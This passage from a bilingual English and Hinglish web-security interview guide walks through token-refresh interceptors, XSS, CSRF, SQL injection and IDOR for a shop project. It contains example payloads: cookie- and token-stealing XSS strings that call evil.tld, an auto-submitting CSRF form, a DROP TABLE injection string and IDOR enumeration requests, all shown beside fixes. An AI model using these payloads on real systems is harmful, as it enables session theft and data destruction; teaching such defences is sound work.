  // callers 2..10 fall straight through to the `return` and await the same one.
  refreshPromise ??= (async () => {
    try {
      const res = await axios.post('/api/auth/refresh', {}, { withCredentials: true });
      const token = res.data.data.accessToken;
      tokenStore.set(token);
      return token;
    } catch (err) {
      tokenStore.set(null);
      onAuthFailure?.();      // tell React the session is over
      throw err;
    } finally {
      // Clear regardless of outcome, or a FAILED refresh poisons every later attempt:
      // the rejected promise stays cached and every future 401 re-awaits the same rejection.
      refreshPromise = null;
    }
  })();

  return refreshPromise;
}
```

**Three details that are easy to get wrong, and each is worth a follow-up question:**

1. **The refresh call uses bare `axios`, not the `http` instance.** Going through `http` would
   re-enter this very interceptor if the refresh itself 401s — and recurse until the stack blows.
2. **`original._retry = true`** before retrying. Without it, a retried request that 401s *again*
   restarts the whole cycle: an infinite loop of refresh-retry-401.
3. **`finally { refreshPromise = null }`.** If you only cleared it on success, one failed refresh
   would leave a permanently-rejected promise cached, and every subsequent 401 for the rest of the
   session would await that same rejection. The user could never recover without a hard reload.

**And a fourth, subtler one — only an *expired* token is refreshable.** A 401 with code
`UNAUTHENTICATED` (bad signature, malformed, signed with a key we do not recognise) means the session
is genuinely dead. Refreshing would just fail again. So the interceptor checks the *error code*, not
just the status:

```ts
const isExpired = status === 401 && code === 'TOKEN_EXPIRED';
```

That distinction is created on the server — `server/src/middleware/authenticate.ts:67` maps
`jwt.TokenExpiredError` to `TOKEN_EXPIRED` and everything else to `UNAUTHENTICATED` — and the comment
there explains why collapsing them is bad: *"either the client retries forever on a token that can
never be made valid, or it logs the user out every 15 minutes. Short-lived access tokens are only
usable because this distinction lets the frontend's response interceptor tell 'refresh me' apart from
'log me out'."* The two files are designed as a pair.

**This project.** `src/lib/apiClient.ts:109` (`refreshPromise`), `:111-136` (`refreshAccessToken`
with the `??=`, the bare axios, and the `finally`), `:141-173` (the response interceptor),
`:151` (`isExpired`), `:154` (`_retry`), `:166-169` (a genuinely dead session clears the token and
calls `onAuthFailure`). The bridge back into React is `src/context/AuthContext.tsx:163`:
`tokenStore.onAuthFailure(() => dispatch({ type: 'LOGOUT' }))` — the interceptor lives outside React
and cannot dispatch, so this callback is how React state catches up with reality instead of showing a
phantom session.

### 🇮🇳 हिंदी

**Problem.** App ek page load karta hai. Das React Query hooks das parallel requests bhejte hain.
Access token tees second pehle expire ho chuka hai. **Dason ko 401 milta hai.**

Naive interceptor — "401 aaye to refresh karo aur retry karo" — ab **das refresh calls** bhej deta
hai. Aur yahin se baat bekaar se badalkar tabaahi ban jaati hai: **server par refresh-token rotation
laga hai, to pehla refresh token kha jaata hai aur rotate kar deta hai. Baaki nau aisa token pesh
karte hain jo pehle hi rotate ho chuka hai — jisko server bilkul sahi tareeke se token REUSE samajhta
hai, aur poori family revoke kar deta hai.**

**User log out ho gaya. Bina kisi wajah ke. Sirf ek page normally load karne par.**

Yeh kaalpanik nahi hai. Rotation implement karne ke agle din yahi bug sabse pehle milti hai, aur yeh
bahut achha interview sawaal hai kyunki isme do subsystems ek saath dimaag mein rakhne padte hain.

**Fix: single-flight.** **Pehla** 401 refresh shuru karta hai aur promise store kar leta hai. Jitne
bhi 401 refresh ke chalte hue aate hain, woh **usi promise ka intezaar** karte hain, apna naya nahi
chalate. Ek refresh call. Das retried requests. Na reuse, na logout.

**Teen detail jo aksar galat hoti hain:**

1. **Refresh call `http` instance se nahi, plain `axios` se jaati hai.** `http` se jaati to refresh
   khud 401 hone par isi interceptor mein wapas ghus jaati — aur stack phat jaata.
2. **`original._retry = true`** retry se pehle. Iske bina, retried request phir 401 de to poora cycle
   dobara shuru: refresh-retry-401 ka infinite loop.
3. **`finally { refreshPromise = null }`.** Agar sirf success par clear karte, to ek failed refresh
   hamesha ke liye rejected promise cache kar deta, aur poore session ke baaki har 401 usi rejection
   ka intezaar karta. User hard reload ke bina kabhi ubar hi nahi paata.

**Aur ek chauthi, mehendi baat — sirf *expired* token refresh ho sakta hai.** `UNAUTHENTICATED` code
wala 401 (galat signature, malformed) matlab session sach mein mar chuka hai; refresh se bhi wahi
fail hoga. Isliye interceptor status ke saath *error code* bhi dekhta hai. Yeh farak server banata
hai — `authenticate.ts:67` — aur dono files jodi ki tarah design ki gayi hain.

**Is project mein.** `src/lib/apiClient.ts:109`, `:111-136`, `:141-173`, `:151`, `:154`, `:166-169`,
aur React tak wapas ka pul `src/context/AuthContext.tsx:163`.

---

### Common mistake — the naive refresh interceptor

```ts
// ❌ BROKEN — ten concurrent 401s = ten refresh calls. With rotation on the server,
// nine of them look like TOKEN THEFT, the family is revoked, and the user is
// logged out for the crime of loading a page.
http.interceptors.response.use(null, async (error) => {
  if (error.response?.status === 401) {
    const { data } = await http.post('/auth/refresh');   // also: recurses through itself!
    tokenStore.set(data.accessToken);
    return http(error.config);                           // also: no _retry guard -> infinite loop
  }
  return Promise.reject(error);
});

// ✅ FIXED — one in-flight refresh, shared by every waiter.
let refreshPromise: Promise<string> | null = null;
async function refreshAccessToken() {
  refreshPromise ??= (async () => {
    try { /* bare axios, not `http` */ }
    finally { refreshPromise = null; }   // clear on failure too
  })();
  return refreshPromise;
}
// -> src/lib/apiClient.ts:111
```

---

### Interview questions — §5

**Basic — "How do you refresh an expired access token transparently?"**
> An axios response interceptor: on a 401 with code `TOKEN_EXPIRED`, call `/auth/refresh`, set the new token, and retry the original request with a `_retry` flag to prevent looping.

**Intermediate — "Ten requests fire at once and all get 401. What happens?"**
> With a naive interceptor, ten refresh calls. Wasteful at best — and with refresh-token rotation, catastrophic: nine of them present an already-rotated token, the server flags reuse, revokes the family, and logs the user out. The fix is a single-flight queue: the first 401 starts the refresh and stores the promise; every other 401 awaits it.

**Advanced — "Why must `refreshPromise` be cleared in a `finally` and not just on success?"**
> Because a rejected promise is still a settled, cached promise. If you only null it on success, a single failed refresh (a 30-second network blip) leaves a permanently-rejected promise in the module, and every subsequent 401 for the rest of the session `await`s that same rejection. The user's session is now unrecoverable without a full page reload — even though the network came back ten seconds later. `finally` (`apiClient.ts:129`) is what makes the failure transient instead of terminal.

---

## 6. XSS — and the four ways you break React's default protection

### 🇬🇧 English

**Concept.** Cross-Site Scripting: an attacker gets **their** JavaScript to run in **your** origin,
in **your user's** browser. Once that happens, the attacker's code has every capability your code has:
read your DOM, read your in-memory token, call your API with the user's cookies attached, keylog the
password field, rewrite the checkout form's destination account.

Three flavours:
- **Stored** — the payload is saved in your database (a product review body) and served to every
  visitor. The worst kind: one injection, thousands of victims, and it persists.
- **Reflected** — the payload is in the URL (`?q=<script>…`) and echoed back into the page. Requires
  the victim to click a crafted link.
- **DOM-based** — no server involved; your own JS reads `location.hash` and writes it into `innerHTML`.

**How React protects you by default — and what it actually does.** React **escapes every value you
interpolate into JSX**. `{userInput}` never becomes markup:

```jsx
const review = '<img src=x onerror="fetch(`//evil.tld?c=`+document.cookie)">';
<p>{review}</p>
// renders the literal TEXT: &lt;img src=x onerror=...&gt;
// The browser displays a string. It does not parse a tag. There is no injection.
```

This is why XSS is *rare* in React apps and *endemic* in jQuery apps. It is also why React developers
tend to have no idea how XSS works — right up until they do one of the following four things.

**THE FOUR WAYS YOU BREAK IT:**

**1. `dangerouslySetInnerHTML`.** The name is a warning, and it is accurate. This bypasses escaping
entirely and hands the string to the HTML parser.

```jsx
// ❌ Stored XSS. Every visitor to this product page runs the attacker's script.
<div dangerouslySetInnerHTML={{ __html: review.body }} />

// ✅ If you MUST render user HTML (a rich-text editor), sanitise it with a
// battle-tested library, on a strict ALLOW-list:
import DOMPurify from 'dompurify';
<div dangerouslySetInnerHTML={{ __html: DOMPurify.sanitize(review.body) }} />
// Better still: don't accept HTML. Accept markdown, render it yourself, and
// escape everything the renderer does not explicitly allow.
```

Do **not** write your own sanitiser. You will block `<script>`, and lose to
`<img src=x onerror=…>`, then block `onerror` and lose to `<svg onload=…>`, then lose to
`javascript:` URLs, then to `<iframe srcdoc>`, then to mutation-XSS where the parser rewrites your
"clean" HTML into something executable. This is a game with a hundred moves and you know six of them.

**2. `href={userInput}` — the `javascript:` URL.** This one catches people who *do* know about
`dangerouslySetInnerHTML`, because it looks completely innocent:

```jsx
// ❌ XSS. React escapes CONTENT; it does not validate URL SCHEMES.
// If `user.website` is `javascript:fetch('//evil.tld?t='+token)`, clicking the
// link executes it. Same for <iframe src>, <form action>, <object data>.
<a href={user.website}>My site</a>

// ✅ Validate the scheme against an allow-list before rendering.
function safeHref(url: string): string | undefined {
  try {
    const parsed = new URL(url, window.location.origin);
    return ['http:', 'https:', 'mailto:'].includes(parsed.protocol) ? parsed.href : undefined;
  } catch {
    return undefined;   // not a URL at all
  }
}
<a href={safeHref(user.website)} rel="noopener noreferrer" target="_blank">My site</a>
```

(React 19 warns about `javascript:` URLs in `href`, but do not rely on a dev-mode warning as your
security control — and it does not cover every attribute.)

**3. Injecting into a `<script>` or a style.** `<script>{`var config = ${JSON.stringify(data)}`}</script>`
— a value containing `</script>` closes your tag early and everything after it is fresh markup.
Never build script bodies from data.

**4. Passing user data into a `dangerously`-flavoured third-party component** — a chart library's
`tooltipFormatter` that renders HTML, a markdown renderer with `html: true`, a "rich text" prop. Read
the docs. If a prop renders HTML, it is the same hole with a friendlier name.

**Content Security Policy — the second line of defence.** CSP is a response header that tells the
browser *what it is allowed to execute*. Even if an attacker injects a `<script>`, a strict CSP means
the browser refuses to run it.

```
Content-Security-Policy:
  default-src 'self';
  script-src 'self' 'nonce-rAnd0m';      /* only OUR scripts, tagged with this request's nonce */
  object-src 'none';                     /* no Flash/plugins */
  base-uri 'none';                       /* stops <base> tag hijacking of relative URLs */
  frame-ancestors 'none';                /* clickjacking: nobody may iframe us */
  connect-src 'self' https://api.shopsphere.dev;   /* exfiltration is harder */
```

The two that matter most: **`script-src` without `'unsafe-inline'`** (an injected inline `<script>`
simply does not run) and **`connect-src`** (even if something *does* run, it cannot `fetch()` the
stolen token to `evil.tld`). A CSP with `'unsafe-inline'` in `script-src` provides approximately no
XSS protection, and a great many production CSPs have exactly that.

**This project.**
- React's default escaping does the work; **there is no `dangerouslySetInnerHTML` anywhere in `src/`.** That is the finding, and it is the right one.
- `server/src/app.ts:51` — `helmet()` sets a strict default CSP plus `X-Content-Type-Options: nosniff`, `X-Frame-Options`, `Referrer-Policy` and friends. The comment notes the API serves JSON and images, never HTML, so its CSP is not load-bearing *there* — the SPA's own host is where the CSP matters, and that is where you would add the header (nginx, §13 of doc 07).
- `server/src/middleware/upload.ts:27` — **SVG is deliberately excluded from the allowed image types**, "even though it is an image: an SVG is an XML document that can carry `<script>`, so serving a user-uploaded SVG from your own origin is a stored-XSS primitive." That is XSS defence in a place most people never think to look.
- `server/src/app.ts:89-99` — uploads are served with `X-Content-Type-Options: nosniff`, so the browser cannot MIME-sniff an uploaded file's *contents* and decide to execute something we said was an image.

### 🇮🇳 हिंदी

**Concept.** Cross-Site Scripting: attacker **apna** JavaScript **aapke** origin par, **aapke user**
ke browser mein chala leta hai. Uske baad uske code ke paas wahi saari taakat hai jo aapke code ke
paas hai: DOM padhna, in-memory token padhna, user ki cookies ke saath aapki API call karna, password
field keylog karna, checkout form ka destination account badal dena.

**React default mein kaise bachata hai.** React **JSX mein interpolate ki gayi har value ko escape**
kar deta hai. `{userInput}` kabhi markup nahi banta — browser use text ki tarah dikhata hai, tag parse
nahi karta. Isliye React apps mein XSS *kam* hoti hai aur jQuery apps mein *aam*. Aur isi wajah se
React developers ko aksar XSS ka pata hi nahi hota — jab tak woh in chaar mein se koi ek kaam na kar
dein.

**CHAAR TAREEKE JISSE AAP YEH PROTECTION TOD DETE HO:**

1. **`dangerouslySetInnerHTML`.** Naam khud chetavni hai. Escaping poori tarah bypass ho jaati hai.
   Agar user HTML render karna hi hai (rich-text editor), to DOMPurify jaisi tested library se, strict
   allow-list par sanitise karo. **Apna sanitiser mat likho** — aap `<script>` block karoge aur
   `<img src=x onerror=…>` se haaroge, phir `onerror` block karoge aur `<svg onload=…>` se haaroge,
   phir `javascript:` URL se, phir `<iframe srcdoc>` se, phir mutation-XSS se. Yeh sau chaal ka khel
   hai aur aapko chhe pata hain.

2. **`href={userInput}` — `javascript:` URL.** Yeh unko bhi pakadta hai jo
   `dangerouslySetInnerHTML` jaante hain, kyunki dikhne mein bilkul maasoom hai. **React CONTENT
   escape karta hai; URL SCHEME validate nahi karta.** Agar `user.website` mein
   `javascript:fetch('//evil.tld?t='+token)` hai, to link click karte hi chal jaayega. Scheme ko
   allow-list se validate karo (`http:`, `https:`, `mailto:`).

3. **`<script>` ya style ke andar inject karna.** `</script>` wali value aapka tag jaldi band kar deti
   hai aur uske baad ka sab naya markup hai.

4. **Kisi third-party component ke HTML-rendering prop mein user data daalna** — chart library ka
   `tooltipFormatter`, markdown renderer ka `html: true`. Docs padho. Agar prop HTML render karta hai,
   to wahi chhed hai, bas naam pyaara hai.

**CSP — doosri deewar.** CSP ek response header hai jo browser ko batata hai ki **kya execute karne
ki ijaazat hai**. Attacker `<script>` inject bhi kar de, to strict CSP ke saath browser usko chalane
se mana kar deta hai. Do cheezein sabse zyada matter karti hain: **`script-src` bina `'unsafe-inline'`**
(injected inline script chalta hi nahi) aur **`connect-src`** (kuch chal bhi jaaye to chura hua token
`evil.tld` par `fetch()` nahi kar sakta). Jis CSP ke `script-src` mein `'unsafe-inline'` hai, woh XSS
se lagbhag zero bachaav deta hai — aur bahut saari production CSPs mein bilkul yahi likha hai.

**Is project mein.** `src/` mein **`dangerouslySetInnerHTML` kahin nahi hai** — yahi sahi hai.
`server/src/app.ts:51` par `helmet()`. `server/src/middleware/upload.ts:27` par **SVG jaan-boojhkar
allowed types se bahar** hai (SVG ek XML document hai jo `<script>` le ja sakta hai — apne origin se
user ka SVG serve karna stored-XSS ka darwaza hai). `server/src/app.ts:89-99` par uploads
`X-Content-Type-Options: nosniff` ke saath serve hote hain.

---

### Interview questions — §6

**Basic — "Is React safe from XSS?"**
> By default it escapes interpolated values, so the common case is safe. It is not *immune*: `dangerouslySetInnerHTML`, `javascript:` URLs in `href`/`src`, injection into `<script>`, and HTML-rendering props on third-party components all bypass it.

**Intermediate — "A user's profile has a website field, rendered as `<a href={user.website}>`. Is that safe?"**
> No. React escapes content, not URL schemes. `javascript:alert(1)` in that field executes on click. Validate the protocol against an allow-list of `http:`/`https:`/`mailto:` before rendering, and add `rel="noopener noreferrer"` on `target="_blank"` links (otherwise the opened page gets a `window.opener` handle back to yours and can redirect it — reverse tabnabbing).

**Advanced — "You have a strict CSP and an httpOnly refresh cookie. Someone still gets stored XSS in a product review. Walk me through the damage."**
> First, if the CSP genuinely has no `'unsafe-inline'` in `script-src` and uses nonces, the injected inline script does not execute at all — that is the whole point of CSP as a second layer. Assume it executes anyway (an `'unsafe-eval'`, a permissive `script-src` host, a DOM-XSS sink in a whitelisted script). Then: the attacker cannot read the refresh cookie (httpOnly), but they *can* read the in-memory access token from module scope, and they *can* call `/api/auth/refresh` from the victim's browser because the browser attaches the cookie automatically. So they own the session for as long as that page is open, and they can act as the user — place orders, change the shipping address, read order history. What `connect-src` buys you is that they may not be able to *exfiltrate* what they read to their own server. The blast radius is the page's lifetime rather than the token's lifetime. Honest conclusion: XSS is a full session compromise, the token-storage design bounds *how long* and *from where*, and CSP is what stops it executing in the first place. Defence in depth means every layer buys you something and none of them is sufficient alone.

---

## 7. CSRF — and why SameSite mitigates it

### 🇬🇧 English

**Concept.** Cross-Site Request Forgery. The victim is **logged into your site**. They visit
`evil.tld`, which contains:

```html
<form action="https://shop.example.com/api/orders" method="POST" id="f">
  <input name="items" value='[{"productId":999,"quantity":50}]'>
</form>
<script>f.submit()</script>
<!-- Or, with no JS at all: <img src="https://bank.com/transfer?to=attacker&amt=5000"> -->
```

The browser sends the request **with your cookies attached**, because that is what browsers do:
cookies are scoped to the *destination*, not to the page that triggered the request. The victim did
not click anything. From your server's point of view, it is an authenticated request from a logged-in
user, and it is completely indistinguishable from a real one.

**The key insight — and it is the one that makes CSRF click.** CSRF exploits **ambient authority**:
credentials the browser attaches *automatically*. Cookies have it. HTTP Basic auth has it. Client
certificates have it. **`Authorization: Bearer <token>` does not** — a header must be set by
JavaScript, and `evil.tld`'s JavaScript cannot make a cross-origin request read your token *or* set
that header on a request the browser sends for it.

**Therefore: an SPA that sends its access token in an `Authorization` header is structurally immune to
CSRF for those requests.** That is not luck; it is a direct consequence of the design in §3, and it is
worth saying out loud in an interview.

**The defences:**

1. **`SameSite` cookies — the modern primary defence.**
   - `SameSite=Strict` — the browser attaches the cookie **only** to requests originating from your
     own site. `evil.tld`'s forged POST arrives with **no cookie**, so it is an anonymous request and
     your endpoint 401s. The trade-off: a user clicking a link *to your site from an email* also
     arrives without the cookie, so they appear logged out on first paint. For a refresh cookie that
     is only ever used by `fetch()` from your own SPA, that constraint does not exist — which is what
     makes `Strict` free here.
   - `SameSite=Lax` (the browser default now) — the cookie is attached on **top-level GET
     navigations** (clicking a link into your site) but not on cross-site POSTs or iframe/img
     subresource requests. This kills classic form-based CSRF while preserving the email-link flow. It
     is the right default for a session cookie.
   - `SameSite=None` — sends the cookie cross-site. **Requires `Secure`.** Only for genuine
     third-party contexts (an embedded widget), and it puts you fully back on CSRF tokens.

2. **CSRF tokens (synchroniser token pattern).** The server issues a random token, embeds it in the
   page/form, and requires it in the request body or an `X-CSRF-Token` header. `evil.tld` cannot read
   it (the same-origin policy stops them reading your HTML), so they cannot forge a valid request.
   **You still need this when:** you support browsers without SameSite enforcement; your cookie must be
   `SameSite=None`; or you want defence in depth on genuinely dangerous state changes. The
   double-submit-cookie variant (a token in a JS-readable cookie *and* mirrored in a header) is common
   because it needs no server-side state — but it is weaker: any subdomain that can set a cookie on
   your parent domain can defeat it.

3. **Do not use GET for state changes.** `GET /transfer?to=x&amt=5000` is CSRF-able with a bare
   `<img>` tag and no JavaScript at all. GET must be safe and idempotent — this is not REST pedantry, it
   is a security property.

4. **CORS is not a CSRF defence.** This is the most common misconception in this entire document. The
   browser *sends* the forged request regardless; CORS only decides whether the attacker's JS is
   allowed to **read the response**. A CSRF that transfers money does not care about the response. See
   §13.

**This project.** `server/src/modules/auth/auth.tokens.ts:137-150` — `sameSite: 'strict'` on the
refresh cookie, with the reasoning at `:115-126`: *"We can afford 'strict' rather than 'lax' because
this cookie is only ever used by a `fetch()` from our own SPA — there is no 'user clicks an email link
and must arrive logged in' flow to break."* And the cookie is scoped to `path: '/api/auth'`, so it is
not even attached to `/api/products` — a forged request to any other endpoint carries no credential at
all. Every other authenticated request in the app uses `Authorization: Bearer` from memory
(`src/lib/apiClient.ts:97-102`), which is not ambient authority and therefore not forgeable.

### 🇮🇳 हिंदी

**Concept.** Cross-Site Request Forgery. Victim **aapki site par logged in hai**. Woh `evil.tld` par
jaata hai, jahan ek chhupa hua form hai jo apne aap submit ho jaata hai (ya sirf ek `<img src=...>`
tag, bina kisi JS ke). Browser us request ke saath **aapki cookies laga deta hai**, kyunki cookies
*destination* se bandhi hoti hain, us page se nahi jisne request bheji. Victim ne kuch click kiya hi
nahi. Aapke server ko yeh ek logged-in user ki bilkul asli authenticated request lagti hai.

**Sabse zaroori baat.** CSRF **ambient authority** ka faayda uthata hai — woh credentials jo browser
**apne aap** laga deta hai. Cookies mein yeh hai. HTTP Basic auth mein hai. **`Authorization: Bearer`
mein NAHI hai** — header JavaScript ko set karna padta hai, aur `evil.tld` ka JavaScript na aapka token
padh sakta hai na browser ki bheji hui request par woh header laga sakta hai.

**Isliye: jo SPA apna access token `Authorization` header mein bhejta hai, woh un requests ke liye
structurally CSRF-proof hai.** Yeh kismat nahi, §3 wale design ka seedha nateeja hai — aur interview
mein yeh zor se bolne layak baat hai.

**Bachaav:**

1. **`SameSite` cookies.** `Strict` — cookie sirf aapki apni site se shuru hui requests par lagti hai;
   `evil.tld` ka forged POST **bina cookie** ke pahunchta hai aur 401 kha jaata hai. `Lax` (aajkal ka
   default) — top-level GET navigation par cookie lagti hai (email ka link) par cross-site POST par
   nahi. `None` — cross-site bhejti hai, `Secure` zaroori, aur aap wapas CSRF tokens par aa jaate ho.
2. **CSRF token** — jab SameSite kaafi nahi (third-party embed, purane browsers), ya defence in depth
   chahiye.
3. **State change ke liye GET kabhi mat use karo.** `GET /transfer?...` sirf ek `<img>` tag se CSRF ho
   jaata hai.
4. **CORS CSRF ka bachaav NAHI hai.** Yeh is poore document ki sabse aam galatfehmi hai. Browser forged
   request **bhejta hi hai**; CORS sirf yeh tay karta hai ki attacker ka JS **response padh sakta hai
   ya nahi**. Jo CSRF paise transfer kar deta hai, usko response se matlab hi nahi. §13 dekhiye.

**Is project mein.** `auth.tokens.ts:137-150` — refresh cookie par `sameSite: 'strict'`, aur
`path: '/api/auth'` (to woh `/api/products` par lagti hi nahi). Baaki har authenticated request memory
se `Authorization: Bearer` bhejti hai (`src/lib/apiClient.ts:97-102`) — jo ambient authority hai hi
nahi, isliye forge ho hi nahi sakti.

---

### Interview questions — §7

**Basic — "What is CSRF?"**
> A malicious site causes the victim's browser to send an authenticated request to your site, using credentials the browser attaches automatically (cookies). The victim never consented; the request looks legitimate.

**Intermediate — "Does an SPA using `Authorization: Bearer` need CSRF protection?"**
> For those requests, no — a bearer header is not ambient authority; a cross-origin attacker cannot set it. But any endpoint that authenticates via a **cookie** does, and in this design that is exactly one: `/api/auth/refresh`. It is protected by `SameSite=Strict` (`auth.tokens.ts:141`) and by being scoped to `path: '/api/auth'`.

**Advanced — "Is CORS a CSRF defence?"**
> No, and believing it is has shipped real vulnerabilities. CORS governs whether the attacker's JavaScript may **read a cross-origin response**. The request is still **sent**, and the cookies are still **attached**. A "simple request" (a form POST with `application/x-www-form-urlencoded`) does not even trigger a preflight. If the request has a side effect — transfer money, place an order, delete an account — the attacker never needed the response. CSRF is about the *write*; CORS is about the *read*.

---

## 8. SQL injection — and the one thing you cannot parameterise

### 🇬🇧 English

**Concept.** The oldest bug in the book, and it is still in the OWASP top 10 because people still
build SQL by concatenating strings.

```js
const sql = `SELECT * FROM products WHERE title LIKE '%${q}%'`;   // NEVER
```

Send `q = x'; DROP TABLE users; --` and the string you built is now **two statements**. The database
has no way to know the second one was not your idea: by the time it sees the text, **code and data
have been concatenated into the same string and the boundary between them is gone.** That is the whole
vulnerability, stated exactly.

**Why hand-escaping is a losing game.** You are trying to reconstruct a boundary you already
destroyed, against an attacker who knows more edge cases than you do: alternate quoting styles,
charset tricks (`GBK` multi-byte sequences that swallow your backslash), comment syntax variations,
`\` escapes that behave differently under different `sql_mode`s. You will lose. Not maybe.

**Parameterised queries keep the boundary.** The SQL *text* is fixed and comes only from your source
file. The values travel **separately**, over the wire, and are only ever interpreted as **literals**.
`x'; DROP TABLE users; --` becomes exactly what it should be: a product title nobody sells. **There is
no input that can escape a parameter, because the parameter is never parsed as SQL.**

**AND NOW THE SUBTLE ONE — THE PART THAT SEPARATES A REAL ANSWER FROM A MEMORISED ONE.**

**You cannot parameterise an *identifier*.** A column name, a table name, an `ASC`/`DESC` direction —
these are not values. `ORDER BY ?` is **not valid SQL**, because the query planner must know which
column it is ordering by *before it can plan the query*. There is no placeholder syntax for it, in any
database.

So a dynamic sort column **has to be concatenated into the SQL string.** And the only safe way to
concatenate anything into SQL is to **make sure it never came from the user in the first place.**

That is what a **whitelist** is: the client sends a *key* from a closed set; the server looks that key
up and uses **the SQL it wrote itself.** The user's string is **compared, never interpolated**.

```ts
// server/src/modules/products/product.schema.ts:25
export const SORT_WHITELIST: Record<string, string> = {
  newest:      'p.created_at DESC, p.id DESC',
  price_asc:   'p.price ASC, p.id DESC',
  price_desc:  'p.price DESC, p.id DESC',
  rating_desc: 'p.rating_avg DESC, p.rating_count DESC, p.id DESC',
  title_asc:   'p.title ASC, p.id DESC',
};

// server/src/modules/products/product.service.ts:171
// The user's `sort` is a KEY; this is the server's own SQL. Never the user's text.
const orderBy = SORT_WHITELIST[input.sort] ?? SORT_WHITELIST.newest;
//  ...
//  ORDER BY ${orderBy}          <- safe: `orderBy` provably came from the map above
//  LIMIT ? OFFSET ?             <- values: parameterised
```

Two layers, and they are both load-bearing: **zod rejects an unknown key at the edge**
(`product.schema.ts:46`, `z.enum([...])`), and **the map lookup falls back to `newest`** even if
something got past. Same pattern for any dynamic table name, column name, or direction.

*(Bonus detail in that whitelist worth stealing: every clause ends with `p.id DESC` as a tiebreaker.
Without it, rows with an identical sort key have no defined order, and MySQL is free to return them
differently on page 1 and page 2 — so a product can appear twice, or never, as you page through.
Deterministic pagination requires a **total order**, and only a unique column gives you one.)*

**This project.** The comment at `server/src/modules/products/product.service.ts:16-45` is this whole
section. Every query in the file binds `?` placeholders. Note also:
- `product.service.ts` (`loadGalleries`) builds an `IN (...)` list by generating **one `?` per id** — and the ids came from *our own database*, not from user input, and are *still* bound as parameters. Belt and braces.
- `order.service.ts:194` — `UPDATE products SET stock = stock - ? WHERE id = ? AND stock >= ?`, parameterised even in a transaction.
- `product.service.ts` (`UPDATABLE_COLUMNS`) — the PATCH builds its `SET` clause from a **hard-coded map**, never from `Object.keys(input)`. That is **mass-assignment** defence: `Object.keys` would let a client send `{"role": "admin"}` or `{"rating_avg": 5}` and have it written straight through. Zod has already stripped unknown keys; this map is the second lock on the same door.

### 🇮🇳 हिंदी

**Concept.** Kitaab ki sabse purani bug, aur aaj bhi OWASP top 10 mein hai kyunki log abhi bhi string
jodkar SQL banate hain.

```js
const sql = `SELECT * FROM products WHERE title LIKE '%${q}%'`;   // KABHI NAHI
```

`q = x'; DROP TABLE users; --` bhej do, aur aapki banayi hui string ab **do statements** hai. Database
ko pata hi nahi chal sakta ki doosra wala aapka idea nahi tha: jab tak text uske paas pahunchta hai,
**code aur data ek hi string mein jud chuke hain aur unke beech ki lakeer mit chuki hai.** Bas yahi
poori vulnerability hai.

**Haath se escape karna haarne wala khel hai.** Aap us lakeer ko dobara banane ki koshish kar rahe ho
jo aap khud mita chuke ho — us attacker ke khilaaf jisko aapse zyada edge cases pata hain: alag
quoting styles, charset tricks, comment syntax, alag `sql_mode` mein alag `\` behaviour. Aap haaroge.
Shayad nahi — pakka.

**Parameterised query lakeer bacha leti hai.** SQL ka *text* fix hai aur sirf aapki file se aata hai.
Values **alag** jaati hain aur hamesha sirf **literal** ki tarah padhi jaati hain.
**Koi input parameter se bahar nikal hi nahi sakta, kyunki parameter kabhi SQL ki tarah parse hota hi
nahi.**

**AB WOH BAAREEK BAAT — JO RATTA-MAARE JAWAB SE ASLI JAWAB KO ALAG KARTI HAI.**

**Aap *identifier* ko parameterise nahi kar sakte.** Column ka naam, table ka naam, `ASC`/`DESC` —
yeh values nahi hain. `ORDER BY ?` **valid SQL hai hi nahi**, kyunki query planner ko plan banane se
*pehle* pata hona chahiye ki kis column par order karna hai. Kisi bhi database mein iske liye
placeholder syntax hai hi nahi.

To dynamic sort column ko **SQL string mein jodna hi padega.** Aur SQL mein kuch bhi jodne ka ekmatra
surakshit tareeka hai: **yeh pakka karo ki woh cheez user se aayi hi nahi thi.**

Yahi **whitelist** hai: client ek band set se *key* bhejta hai; server us key ko dhoondkar **apni likhi
hui SQL** use karta hai. User ki string **compare hoti hai, interpolate kabhi nahi.**
`product.schema.ts:25` (`SORT_WHITELIST`) aur `product.service.ts:171` (`SORT_WHITELIST[input.sort] ??
SORT_WHITELIST.newest`). Do parat: zod edge par unknown key reject karta hai, aur map lookup ka
fallback `newest` hai.

*(Us whitelist ki ek aur cheez chura lene layak hai: har clause `p.id DESC` par khatam hota hai —
tiebreaker. Iske bina ek jaise sort key wali rows ka koi tay order nahi hota, aur MySQL page 1 aur
page 2 par unko alag laut sakta hai — matlab ek product do baar dikh sakta hai, ya bilkul nahi.
Deterministic pagination ke liye **total order** chahiye, aur woh sirf unique column deta hai.)*

**Is project mein.** `product.service.ts:16-45` ka comment yahi poora section hai. Aur
`UPDATABLE_COLUMNS` map — PATCH apna `SET` clause ek **hard-coded map** se banata hai,
`Object.keys(input)` se nahi. Yeh **mass-assignment** ka bachaav hai.

---

### Interview questions — §8

**Basic — "How do you prevent SQL injection?"**
> Parameterised queries / prepared statements. Never build SQL by concatenating user input. An ORM does this for you — but only until you reach for its raw-SQL escape hatch.

**Intermediate — "The user picks the sort column from a dropdown. How do you build `ORDER BY`?"**
> You cannot parameterise an identifier — `ORDER BY ?` is not valid SQL, because the planner needs the column before it can plan. So the sort key goes through a **whitelist**: the client sends `price_asc`, the server looks it up in a map it wrote and uses *its own* SQL string. The user's text is compared, never interpolated. `product.schema.ts:25`.

**Advanced — "Are ORMs and query builders immune?"**
> No. They are safe for the query shapes they model, and every one of them has a raw escape hatch (`knex.raw`, `sequelize.query`, Prisma's `$queryRawUnsafe`) that is exactly as dangerous as string concatenation — the name `$queryRawUnsafe` is Prisma telling you so. They also do not solve the identifier problem: dynamic `orderBy` in an ORM still needs a whitelist, and some ORMs will happily accept a column name from an object key you got from `req.query`, which is both injection *and* mass assignment. The other class people miss: **second-order injection**, where you safely *store* a malicious string and then unsafely *interpolate* it later in a different query. Parameterise on the way out too.

---

## 9. IDOR / Broken Object Level Authorization

### 🇬🇧 English

**Concept.** IDOR — Insecure Direct Object Reference, now formally **OWASP API #1: Broken Object Level
Authorization**. The single most exploited API bug in the world.

The naive handler:

```ts
// ❌ THIS IS A DATA BREACH.
app.get('/api/orders/:id', authenticate, async (req, res) => {
  const order = await db.query('SELECT * FROM orders WHERE id = ?', [req.params.id]);
  res.json(order);
});
```

It uses a parameterised query. It requires authentication. It is still a breach:

```
GET /api/orders/1043      <- my order. Fine.
GET /api/orders/1042      <- someone else's order. Also fine, apparently.
```

**The caller *is* authenticated — that is the trap.** They have a perfectly valid token. They are
exactly who they say they are. The bug is that we checked **authentication** (who are you?) and forgot
**authorization** (are you allowed to see *this specific object*?).

